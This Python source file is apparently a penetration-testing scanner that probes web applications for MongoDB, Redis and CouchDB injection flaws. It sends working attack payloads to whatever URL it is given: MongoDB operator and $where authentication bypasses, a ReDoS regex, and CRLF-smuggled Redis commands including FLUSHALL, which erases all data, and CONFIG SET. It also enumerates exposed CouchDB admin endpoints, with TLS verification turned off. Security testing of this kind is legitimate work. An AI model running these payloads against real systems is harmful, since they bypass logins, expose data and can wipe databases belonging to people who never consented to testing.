#!/usr/bin/env python3
"""
NoSQL Injection Scanner (v6.0) - OPTIMIZED
Tests for MongoDB, Redis, CouchDB injection vulnerabilities
"""

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import json
import re
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse

class NoSQLScanner:
    """Scanner for NoSQL injection vulnerabilities"""

    def __init__(self, url, output_dir):
        self.url = url
        self.output_dir = output_dir
        self.session = requests.Session()
        
        # OPTIMIZED: Connection pooling and fast timeouts
        retry_strategy = Retry(total=1, backoff_factor=0.1)
        adapter = HTTPAdapter(pool_connections=10, pool_maxsize=20, max_retries=retry_strategy)
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)
        
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.vulnerabilities = []
        self.detected_db = None
        
        # OPTIMIZED: Reduced timeouts for faster scanning
        self.timeout_fast = 3  # For detection (was 5-10)
        self.timeout_test = 5  # For injection tests (was 10)

    # MongoDB injection payloads
    MONGODB_PAYLOADS = [
        {'payload': '{"$ne": null}', 'type': 'JSON', 'description': 'Not equal operator bypass'},
        {'payload': '{"$gt": ""}', 'type': 'JSON', 'description': 'Greater than operator bypass'},
        {'payload': '{"$where": "this.password.match(/.*/)"}', 'type': 'JSON', 'description': 'JavaScript injection'},
        {'payload': '"; return true; var dummy="', 'type': 'String', 'description': 'JavaScript code injection'},
        {'payload': "' || '1'=='1", 'type': 'String', 'description': 'Logic bypass'},
        {'payload': '{"$regex": ".*"}', 'type': 'JSON', 'description': 'Regex match all'},
        # ADVANCED: Array injection para auth bypass
        {'payload': '[$ne]=admin', 'type': 'Array', 'description': 'Array injection - auth bypass', 'parameter_suffix': True},
        {'payload': '{"$nin":[""]}', 'type': 'JSON', 'description': 'Not in array bypass'},
        # ADVANCED: SSJI (Server-Side JavaScript Injection)
        {'payload': '{"$where": "function() { return this.username == \'admin\' || \'1\'==\'1\' }"}', 'type': 'JSON', 'description': 'SSJI - Always true'},
        {'payload': "admin' && this.password.match(/^a/)//", 'type': 'String', 'description': 'JavaScript regex injection'},
        # ADVANCED: ReDoS attack
        {'payload': '{"$regex": "(a+)+$"}', 'type': 'JSON', 'description': 'ReDoS attack', 'expects_timeout': True},
    ]

    # Redis injection payloads
    REDIS_PAYLOADS = [
        {'payload': '\n\r\n*1\r\n$8\r\nFLUSHALL\r\n', 'type': 'RESP', 'description': 'Flush all keys'},
        {'payload': '\n\r\nSET exploit "test"\r\n', 'type': 'RESP', 'description': 'Set command injection'},
        {'payload': '\n\r\nCONFIG SET dir /tmp\r\n', 'type': 'RESP', 'description': 'Config manipulation'},
    ]

    # CouchDB injection payloads
    COUCHDB_PAYLOADS = [
        {'payload': '{"selector":{"_id":{"$gt":null}}}', 'type': 'JSON', 'description': 'Query all documents'},
        {'payload': '/_all_dbs', 'type': 'Path', 'description': 'List all databases'},
        {'payload': '/_all_docs', 'type': 'Path', 'description': 'List all documents'},
    ]

    def scan(self):
        """Main NoSQL scanning function"""
        print(f"[*] Starting NoSQL injection scan for {self.url}")

        try:
            # Detect NoSQL database type
            self.detect_nosql_type()

            # Find potential injection points
            injection_points = self.find_injection_points()

            if not injection_points:
                print("[i] No injection points found for NoSQL testing")
                return []

            # Test MongoDB injections
            if self.detected_db in [None, 'mongodb']:
                self.test_mongodb_injection(injection_points)

            # Test Redis injections
            if self.detected_db in [None, 'redis']:
                self.test_redis_injection(injection_points)

            # Test CouchDB injections
            if self.detected_db in [None, 'couchdb']:
                self.test_couchdb_injection(injection_points)

            # Generate report
            self.generate_report()

        except Exception as e:
            print(f"[!] Error in NoSQL scanning: {e}")

        return self.vulnerabilities

    def detect_nosql_type(self):
        """Detect which NoSQL database is being used"""
        print("[*] Detecting NoSQL database type...")

        try:
            response = self.session.get(self.url, timeout=self.timeout_fast, verify=False)
            headers = response.headers
            content = response.text.lower()

            # Check headers
            server_header = headers.get('Server', '').lower()
            
            if 'mongodb' in server_header or 'mongoose' in content:
                self.detected_db = 'mongodb'
                print("[+] MongoDB detected")
            elif 'redis' in server_header or 'redis' in content:
                self.detected_db = 'redis'
                print("[+] Redis detected")
            elif 'couchdb' in server_header or 'couchdb' in content:
                self.detected_db = 'couchdb'
                print("[+] CouchDB detected")
            else:
                print("[i] No specific NoSQL database detected, testing all")

            # Check error messages
            test_url = urljoin(self.url, '/_test_nosql_12345')
            resp = self.session.get(test_url, timeout=self.timeout_fast, verify=False)
            error_content = resp.text.lower()

            if 'mongodb' in error_content or 'bson' in error_content:
                self.detected_db = 'mongodb'
                print("[+] MongoDB detected from error message")
            elif 'redis' in error_content:
                self.detected_db = 'redis'
                print("[+] Redis detected from error message")

        except Exception as e:
            print(f"[!] Error detecting NoSQL type: {e}")

    def find_injection_points(self):
        """Find potential injection points (parameters)"""
        print("[*] Finding injection points...")

        injection_points = []

        try:
            # Parse URL for GET parameters
            parsed = urlparse(self.url)
            if parsed.query:
                params = parse_qs(parsed.query)
                for param in params.keys():
                    injection_points.append({
                        'type': 'GET',
                        'parameter': param,
                        'url': self.url
                    })

            # Try common API endpoints
            api_endpoints = [
                '/api/login',
                '/api/auth',
                '/api/user',
                '/api/users',
                '/api/search',
                '/api/query',
                '/login',
                '/auth',
                '/search',
            ]

            for endpoint in api_endpoints:
                test_url = urljoin(self.url, endpoint)
                try:
                    resp = self.session.get(test_url, timeout=self.timeout_fast, verify=False)
                    if resp.status_code in [200, 400, 401]:
                        # Endpoint exists, might accept POST data
                        injection_points.append({
                            'type': 'POST',
                            'parameter': 'username',  # Common parameter
                            'url': test_url
                        })
                        injection_points.append({
                            'type': 'POST',
                            'parameter': 'email',
                            'url': test_url
                        })
                except:
                    pass

            print(f"[+] Found {len(injection_points)} potential injection points")

        except Exception as e:
            print(f"[!] Error finding injection points: {e}")

        return injection_points

    def quick_error_detection(self, injection_points):
        """Quick error-based detection using special characters (NoSQLMap method)"""
        test_chars = ["'", '"', "\\", ";", "{", "}"]
        detected_points = []
        
        for point in injection_points[:3]:  # Test top 3 points only
            for char in test_chars:
                try:
                    if point['type'] == 'GET':
                        parsed = urlparse(point['url'])
                        params = parse_qs(parsed.query)
                        params[point['parameter']] = [char]
                        new_query = urlencode(params, doseq=True)
                        test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, 
                                             parsed.params, new_query, parsed.fragment))
                        resp = self.session.get(test_url, timeout=self.timeout_fast, verify=False)
                        
                        # Check for MongoDB error signatures
                        error_signatures = ['ReferenceError', 'SyntaxError', 'MongoError', 'ILLEGAL']
                        if any(sig in resp.text for sig in error_signatures):
                            detected_points.append(point)
                            print(f"[+] Error-based detection on {point['parameter']}")
                            break
                except:
                    pass
        
        return detected_points if detected_points else injection_points[:5]

    def test_mongodb_injection(self, injection_points):
        """Test MongoDB injection vulnerabilities with optimized payload ordering"""
        print("[*] Testing MongoDB injection...")
        
        # Quick error detection first
        priority_points = self.quick_error_detection(injection_points)

        for point in priority_points:
            # Test simple operators first (faster), then complex $where (slower)
            ordered_payloads = sorted(self.MONGODB_PAYLOADS, 
                                     key=lambda x: 0 if '$ne' in x['payload'] or '$gt' in x['payload'] 
                                     else 1 if '$regex' in x['payload'] else 2)
            
            for payload_data in ordered_payloads:
                try:
                    payload = payload_data['payload']
                    
                    if point['type'] == 'GET':
                        # Test GET parameter
                        parsed = urlparse(point['url'])
                        params = parse_qs(parsed.query)
                        params[point['parameter']] = [payload]
                        
                        new_query = urlencode(params, doseq=True)
                        test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, 
                                             parsed.params, new_query, parsed.fragment))
                        
                        resp = self.session.get(test_url, timeout=self.timeout_test, verify=False)
                        baseline_resp = self.session.get(point['url'], timeout=self.timeout_test, verify=False)

                        # Check for different response
                        if self._is_vulnerable_response(resp, baseline_resp):
                            self.vulnerabilities.append({
                                'type': 'MongoDB NoSQL Injection',
                                'severity': 'HIGH',
                                'description': f'Parameter "{point["parameter"]}" vulnerable to MongoDB injection: {payload_data["description"]}',
                                'url': test_url,
                                'payload': payload,
                                'recommendation': 'Use parameterized queries and input validation',
                                'verification': f'curl "{test_url}"'
                            })
                            print(f"[!] MongoDB injection found: {point['parameter']}")
                            break

                    elif point['type'] == 'POST':
                        # Test POST parameter with JSON
                        if payload_data['type'] == 'JSON':
                            try:
                                json_payload = json.loads(payload)
                                data = {point['parameter']: json_payload}
                                resp = self.session.post(point['url'], json=data, timeout=self.timeout_test, verify=False)
                                baseline_resp = self.session.post(point['url'], 
                                    json={point['parameter']: 'normal_value'}, timeout=self.timeout_test, verify=False)

                                if self._is_vulnerable_response(resp, baseline_resp):
                                    self.vulnerabilities.append({
                                        'type': 'MongoDB NoSQL Injection',
                                        'severity': 'CRITICAL',
                                        'description': f'POST parameter "{point["parameter"]}" vulnerable to MongoDB injection: {payload_data["description"]}',
                                        'url': point['url'],
                                        'payload': payload,
                                        'recommendation': 'Use parameterized queries and input validation',
                                        'verification': f'curl -X POST "{point["url"]}" -H "Content-Type: application/json" -d \'{{"' + point["parameter"] + '": ' + payload + '}}\''
                                    })
                                    print(f"[!] MongoDB injection found: {point['parameter']}")
                                    break
                            except:
                                pass

                except Exception as e:
                    pass

    def test_redis_injection(self, injection_points):
        """Test Redis injection vulnerabilities"""
        print("[*] Testing Redis injection...")

        for point in injection_points[:3]:  # Limit testing
            for payload_data in self.REDIS_PAYLOADS:
                try:
                    payload = payload_data['payload']
                    
                    if point['type'] == 'GET':
                        parsed = urlparse(point['url'])
                        params = parse_qs(parsed.query)
                        params[point['parameter']] = [payload]
                        
                        new_query = urlencode(params, doseq=True)
                        test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                             parsed.params, new_query, parsed.fragment))
                        
                        resp = self.session.get(test_url, timeout=self.timeout_test, verify=False)

                        # Check for Redis error messages
                        if any(keyword in resp.text.lower() for keyword in ['redis', 'resp protocol', 'flushall']):
                            self.vulnerabilities.append({
                                'type': 'Redis Injection',
                                'severity': 'CRITICAL',
                                'description': f'Parameter "{point["parameter"]}" vulnerable to Redis command injection',
                                'url': test_url,
                                'payload': payload,
                                'recommendation': 'Never pass user input directly to Redis commands',
                                'verification': f'curl "{test_url}"'
                            })
                            print(f"[!] Redis injection found: {point['parameter']}")
                            break

                except Exception as e:
                    pass

    def test_couchdb_injection(self, injection_points):
        """Test CouchDB injection vulnerabilities"""
        print("[*] Testing CouchDB injection...")

        # Test special CouchDB endpoints
        couchdb_endpoints = ['/_all_dbs', '/_all_docs', '/_utils']
        
        for endpoint in couchdb_endpoints:
            try:
                test_url = urljoin(self.url, endpoint)
                resp = self.session.get(test_url, timeout=self.timeout_fast, verify=False)

                if resp.status_code == 200:
                    try:
                        data = resp.json()
                        if isinstance(data, list) or 'rows' in data:
                            self.vulnerabilities.append({
                                'type': 'CouchDB Exposure',
                                'severity': 'HIGH',
                                'description': f'CouchDB admin endpoint exposed: {endpoint}',
                                'url': test_url,
                                'recommendation': 'Restrict access to CouchDB admin endpoints',
                                'verification': f'curl "{test_url}"'
                            })
                            print(f"[!] CouchDB endpoint exposed: {endpoint}")
                    except:
                        pass

            except Exception as e:
                pass

    def _is_vulnerable_response(self, test_resp, baseline_resp):
        """Compare responses to detect vulnerability"""
        
        # Different status codes
        if test_resp.status_code != baseline_resp.status_code:
            return True

        # Significantly different content length
        if abs(len(test_resp.text) - len(baseline_resp.text)) > 100:
            return True

        # Success indicators
        success_indicators = ['success', 'true', 'logged in', 'welcome', 'dashboard']
        if any(indicator in test_resp.text.lower() for indicator in success_indicators):
            if not any(indicator in baseline_resp.text.lower() for indicator in success_indicators):
                return True

        return False

    def generate_report(self):
        """Generate NoSQL scan report"""
        report_file = f"{self.output_dir}/nosql_scan.json"

        report = {
            'url': self.url,
            'detected_database': self.detected_db,
            'vulnerabilities': self.vulnerabilities
        }

        try:
            with open(report_file, 'w') as f:
                json.dump(report, f, indent=2)
            print(f"[+] NoSQL scan report saved: {report_file}")
        except Exception as e:
            print(f"[!] Error saving report: {e}")

if __name__ == '__main__':
    import sys

    if len(sys.argv) < 2:
        print("Usage: python3 nosql_scanner.py <url> [output_dir]")
        sys.exit(1)

    url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else '.'

    if not url.startswith('http'):
        url = f'https://{url}'

    scanner = NoSQLScanner(url, output_dir)
    vulnerabilities = scanner.scan()

    print(f"\n[*] Found {len(vulnerabilities)} NoSQL injection vulnerabilities")
